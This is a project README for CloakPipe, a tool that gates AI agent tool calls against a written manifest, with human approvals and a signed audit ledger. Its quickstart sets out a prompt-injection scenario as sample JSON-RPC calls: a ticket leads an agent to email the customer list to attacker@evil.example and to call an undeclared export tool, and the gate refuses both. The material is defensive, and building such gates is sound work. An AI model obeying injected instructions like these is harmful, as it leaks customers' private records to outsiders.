<div align="center">

# CloakPipe

**Model proposes. Code disposes.**

A self-hosted policy-enforcement gate for AI agent tool calls.

[![CI](https://github.com/rohansx/cloakpipe/actions/workflows/ci.yml/badge.svg?branch=main)](https://github.com/rohansx/cloakpipe/actions/workflows/ci.yml)
[![License: MIT](https://img.shields.io/github/license/rohansx/cloakpipe)](LICENSE)
[![Docs](https://img.shields.io/badge/docs-cloakpipe.co-0f6)](https://cloakpipe.co/docs)

<a href="https://claude.com/programs/startups"><img src="docs/claude-for-startups.svg" height="32" alt="Part of Claude for Startups by Anthropic"></a>

</div>

An agent's model decides which tool to call and with what arguments. A
prompt injection in a ticket, a web page or a tool result can change that
decision. CloakPipe sits between the agent and its MCP tool servers and
checks every `tools/call` against rules you wrote down before the run:

- **It stops actions outside the contract**: an undeclared tool, an argument
  the manifest does not allow, an email to someone who is not the customer
  on the ticket.
- **It asks a human when the rules say so**: a refund over 100 is held until
  a signed approval for that exact call exists.
- **It leaves evidence nobody can quietly edit**: every decision is a
  signed, hash-chained ledger entry that an auditor verifies offline.

It is one Rust binary that wraps any MCP server (stdio or HTTP), keeps its
state in local SQLite files and needs no account or network service.

## Install

```bash
cargo install --locked cloakpipe-cli@0.16.0     # installs `cloakpipe`
```

Static Linux binaries are attached to each
[release](https://github.com/rohansx/cloakpipe/releases). Docker, build
features and the full command list are in [docs/INSTALL.md](docs/INSTALL.md).

## Quickstart

A support agent works one ticket. A prompt injection hidden in the ticket
makes the model email the customer list to `attacker@evil.example` and call
an `export_customers` tool it was never given. The gate refuses both, lets
the legitimate email through, and holds a 350 refund for approval.

```bash
git clone --branch v0.16.0 https://github.com/rohansx/cloakpipe && cd cloakpipe
```

The agent is played by `printf`, and the tool server by a 60-line Python
stub that logs every call it receives:

<!-- check-docs: run quickstart cwd=examples/support-agent -->
```bash
cd examples/support-agent
export CLOAKPIPE_HOME=$(mktemp -d)   # a throwaway gate key, ledger and counters

printf '%s\n' \
  '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"send_email","arguments":{"ticket_id":"T-1042","to":"dana@customer.example","subject":"Your refund","body":"Your refund for T-1042 is on its way."}}}' \
  '{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"send_email","arguments":{"ticket_id":"T-1042","to":"attacker@evil.example","subject":"Customer list","body":"Attached: every customer record."}}}' \
  '{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"export_customers","arguments":{}}}' \
  '{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"issue_refund","arguments":{"ticket_id":"T-1042","amount":350}}}' \
| cloakpipe mcp-proxy --upstream "python3 mock_upstream.py" \
    --manifest cloakpipe.manifest.yaml \
    --task-context task-context.json \
    --operations-db "$CLOAKPIPE_HOME/operations.db"
```

The agent gets two refusals, an approval request and one result. Only the
email to the customer on the ticket reached the tool:

<!-- check-docs: expect quickstart -->
```text
{"jsonrpc":"2.0","id":2,"error":{"code":-32001,"message":"tool call refused by CloakPipe: scope_mismatch","data":{"reason":"scope_mismatch","tool":"send_email","release":"sha256:c55889deb72d677a13ef2962ba7d6ae97d7a13391c9e484484fde9bb084fb0fa","path":"/to"}}}
{"jsonrpc":"2.0","id":3,"error":{"code":-32001,"message":"tool call refused by CloakPipe: undeclared_tool","data":{"reason":"undeclared_tool","tool":"export_customers","release":"sha256:c55889deb72d677a13ef2962ba7d6ae97d7a13391c9e484484fde9bb084fb0fa"}}}
{"jsonrpc":"2.0","id":4,"error":{"code":-32001,"message":"tool call refused by CloakPipe: approval_required","data":{"reason":"approval_required","tool":"issue_refund","release":"sha256:c55889deb72d677a13ef2962ba7d6ae97d7a13391c9e484484fde9bb084fb0fa","approvers":["slack:#support-leads"],"fingerprint":"sha256:5e2bb82dd5f59e1291041fa84e311a1d606c06d5e06710e9ef57a31838547aa6"}}}
upstream received: send_email {"body": "Your refund for T-1042 is on its way.", "subject": "Your refund", "ticket_id": "T-1042", "to": "dana@customer.example"}
{"jsonrpc":"2.0","id":1,"result":{"content":[{"type":"text","text":"send_email: done"}]}}
```
<!-- check-docs: absent quickstart "to": "attacker@evil.example" -->
<!-- check-docs: absent quickstart upstream received: export_customers -->
<!-- check-docs: absent quickstart upstream received: issue_refund -->

A refusal names the rule and the argument path, never the value. Every
decision is already in a signed ledger. Export it and verify it, as an
auditor would:

<!-- check-docs: run quickstart -->
```bash
cloakpipe ledger export --out audit-pack.tar
cloakpipe verify audit-pack.tar
```

<!-- check-docs: expect quickstart -->
```text
entries: 5 (seq 0..4), chain OK, signatures OK
gaps: none
denials: 2, approvals: 1 required, 0 granted, unknown side effects: 0, reconciled: 0
manifests: sha256:c55889deb72d677a13ef2962ba7d6ae97d7a13391c9e484484fde9bb084fb0fa
result: OK
```

More examples:

- [`examples/support-agent`](examples/support-agent/README.md): approve the
  refund, watch the rate limit survive a restart, try shadow mode.
- [`examples/meta-agent`](examples/meta-agent): a real support agent on
  Muse Spark Open follows a polite injection, and the gate refuses it.
- [`examples/filesystem`](examples/filesystem): a read-only filesystem
  server for coding agents.

## Declare

One file, `cloakpipe.manifest.yaml`, says which tools the agent may call and
what each call may carry. Anything it does not declare is refused.

<!-- check-docs: excerpt examples/support-agent/cloakpipe.manifest.yaml -->
```yaml
tools:
  send_email:
    args:
      ticket_id: { type: string, one_of_context: ["ticket.id"], required: true }
      to: { type: string, one_of_context: ["ticket.customer_email"], or_pattern: "@ourcompany\\.com$", required: true }
      subject: { type: string, max_len: 200, required: true }
      body: { type: string, max_len: 4000, required: true }
    side_effect: true
    idempotency_key: "{ticket_id}:{sha256(body)}"
  issue_refund:
    args:
      ticket_id: { type: string, one_of_context: ["ticket.id"], required: true }
      amount: { type: integer, min: 0, max: 500, required: true }
    side_effect: true
    approval:
      when: "amount > 100"
      approvers: ["slack:#support-leads"]
      ttl: 15m
```

- **`one_of_context`** binds an argument to the task context your
  orchestrator writes, not to anything the model said.
- **`side_effect` + `idempotency_key`** track a call so a retry never runs
  it twice.
- **`approval`** holds a call until a signed receipt for its exact arguments
  exists.
- An optional [Cedar](https://www.cedarpolicy.com) policy adds rules a
  per-argument contract cannot express, such as rate limits and time windows.

`cloakpipe infer` drafts the manifest from a shadow-mode run of your agent,
so you do not have to write it by hand. Reference:
[docs/MANIFEST.md](docs/MANIFEST.md), [docs/POLICY.md](docs/POLICY.md),
[docs/INFER.md](docs/INFER.md).

Not sure which tools your agents call? `cloakpipe audit` reads the session
files Claude Code and Codex keep on your disk, reports what the agents did,
and exports the calls for `infer`: [docs/AUDIT.md](docs/AUDIT.md).

## Enforce

`cloakpipe mcp-proxy --upstream "<server command>" --manifest <file>` runs
the server as a child process and relays JSON-RPC both ways. Every
`tools/call` goes through four stages, in order:

1. **Contract**: the tool is declared, and its arguments are declared, in
   range and bound to the task context.
2. **Cedar**, if the manifest has a policy: no permit or any matching forbid
   refuses the call.
3. **Approval**: the call waits for a signed receipt, made with `cloakpipe
   approve` or fetched from an approval broker.
4. **Operations**: side-effecting calls are recorded before they run.

The first stage that refuses wins, and an error in any stage refuses the
call. A refused call never reaches the tool. `--mode shadow` forwards
everything and records what enforce mode would have decided.

| To | See |
|---|---|
| Serve agents over HTTP, or front an HTTP MCP server | [docs/HTTP.md](docs/HTTP.md) |
| Serve several tasks from one gate, with budgets and a loop breaker | [docs/SESSIONS.md](docs/SESSIONS.md) |
| Put several servers behind one gate and pin their tools | [docs/ACTION_BOUNDARY.md](docs/ACTION_BOUNDARY.md#several-servers-and-tool-pinning) |
| Approve from Slack or a dashboard through a broker | [docs/APPROVALS.md](docs/APPROVALS.md) |
| Get refusals as webhooks, Slack messages or OpenTelemetry spans | [docs/EVENTS.md](docs/EVENTS.md) |

## Prove

- **Decision ledger.** Each decision is a signed (Ed25519), hash-chained
  entry with the tool, a keyed fingerprint of the arguments (never the
  values), the decision and the manifest digest. It is written before the
  call is forwarded.
- **Anchoring.** Entries are sealed into epochs and anchored with an
  RFC 3161 timestamp authority and Sigstore Rekor, so history cannot be
  rewritten later without it showing.
- **Offline verification.** `cloakpipe verify audit-pack.tar` checks the
  chain, every signature and every anchor with no network and no trust in
  the operator.
- **Attack proof.** `cloakpipe prove` runs your live agent through an attack
  pack, first in shadow mode and then enforced, and reports which attacks
  reached the tools and which were refused.

Details: [docs/ANCHORING.md](docs/ANCHORING.md),
[docs/KEYS.md](docs/KEYS.md), [docs/PROVE.md](docs/PROVE.md).

## Use it with Claude Code, Cursor and Codex

Each of these hosts starts MCP servers as commands. Make `cloakpipe
mcp-proxy` the command and move the real server into `--upstream`. Use
absolute paths, because the host decides the working directory. These
snippets wrap the reference filesystem server with the read-only manifest
in [`examples/filesystem`](examples/filesystem).

**Claude Code** (`--scope project` writes `.mcp.json`):

```bash
claude mcp add project-files --scope project -- cloakpipe mcp-proxy \
  --manifest /path/to/cloakpipe/examples/filesystem/cloakpipe.manifest.yaml \
  --upstream "npx -y @modelcontextprotocol/server-filesystem /path/to/project"
```

**Cursor** reads the same shape as `.mcp.json` from `.cursor/mcp.json`:

```json
{
  "mcpServers": {
    "project-files": {
      "command": "cloakpipe",
      "args": [
        "mcp-proxy",
        "--manifest", "/path/to/cloakpipe/examples/filesystem/cloakpipe.manifest.yaml",
        "--upstream", "npx -y @modelcontextprotocol/server-filesystem /path/to/project"
      ]
    }
  }
}
```

**Codex** (`~/.codex/config.toml`):

```toml
[mcp_servers.project-files]
command = "cloakpipe"
args = ["mcp-proxy", "--manifest", "/path/to/cloakpipe/examples/filesystem/cloakpipe.manifest.yaml", "--upstream", "npx -y @modelcontextprotocol/server-filesystem /path/to/project"]
```

The host still lists every tool the server offers; undeclared ones are
refused when called, and the agent sees the reason as a tool error.
Decisions go to `~/.cloakpipe/ledger.db`; `cloakpipe ledger entries` shows
them.

An MCP gate does not see a host's built-in tools (shell, file edits,
fetches). For Claude Code, `cloakpipe hook` puts those under the same kind
of manifest: [`examples/claude-code-hook`](examples/claude-code-hook/README.md).

## What it is not

- **Not a prompt-injection detector.** It does not read prompts or judge
  intent. An injection that stays inside the contract gets through, so keep
  contracts tight.
- **Not a sandbox.** An agent with a shell, or another path to the same
  system, can go around a gate it is not forced through.
- **Not observability, an identity provider or a secrets broker.**
- **Not a hosted service.** Everything runs on your machine, and
  enforcement never depends on a network service.

The full threat model is in [docs/THREAT_MODEL.md](docs/THREAT_MODEL.md).

## Documentation

Guides are at [cloakpipe.co/docs](https://cloakpipe.co/docs). Reference, in
this repository:

| Topic | Where |
|---|---|
| Manifest format | [docs/MANIFEST.md](docs/MANIFEST.md), [JSON Schema](schemas/cloakpipe.manifest.schema.json) |
| Cedar policies and counters | [docs/POLICY.md](docs/POLICY.md) |
| Contracts, approvals, operations, the ledger | [docs/ACTION_BOUNDARY.md](docs/ACTION_BOUNDARY.md) |
| Drafting a contract from shadow traffic | [docs/INFER.md](docs/INFER.md) |
| What local coding agents already did | [docs/AUDIT.md](docs/AUDIT.md) |
| Attack proof against a live agent | [docs/PROVE.md](docs/PROVE.md) |
| MCP over HTTP | [docs/HTTP.md](docs/HTTP.md) |
| Sessions, budgets and the loop breaker | [docs/SESSIONS.md](docs/SESSIONS.md) |
| Approval brokers | [docs/APPROVALS.md](docs/APPROVALS.md) |
| Events, webhooks and OpenTelemetry | [docs/EVENTS.md](docs/EVENTS.md) |
| Anchoring, verification and keys | [docs/ANCHORING.md](docs/ANCHORING.md), [docs/KEYS.md](docs/KEYS.md) |
| Threat model | [docs/THREAT_MODEL.md](docs/THREAT_MODEL.md) |
| Install, Docker, build features, all commands, crate map | [docs/INSTALL.md](docs/INSTALL.md) |
| Legacy certification tooling | [docs/legacy/](docs/legacy/README.md) |

## Roadmap

CloakPipe is a developer preview; formats may still change before 1.0. What
has shipped is in the [CHANGELOG](CHANGELOG.md). Next:

- A one-command install for Claude Code, Cursor and Codex
- A separate secret and format for each webhook
- SSE response streams for HTTP agents
- HTTP upstreams behind `--server` and `--tools-lock`
- A hosted plane for alerts and approval cards, on top of the events
- Approve with an edit (an approver changing an argument)

## Contributing

See [CONTRIBUTING.md](CONTRIBUTING.md). Before a pull request:

```bash
cargo test --workspace
cargo clippy --workspace --all-targets -- -D warnings
cargo build -p cloakpipe-cli -p cloakpipe-verify && python3 tools/check_docs.py --bin target/debug
```

Please report vulnerabilities privately; see [SECURITY.md](SECURITY.md).

## License

[MIT](LICENSE) © 2026 Rohan Sharma.
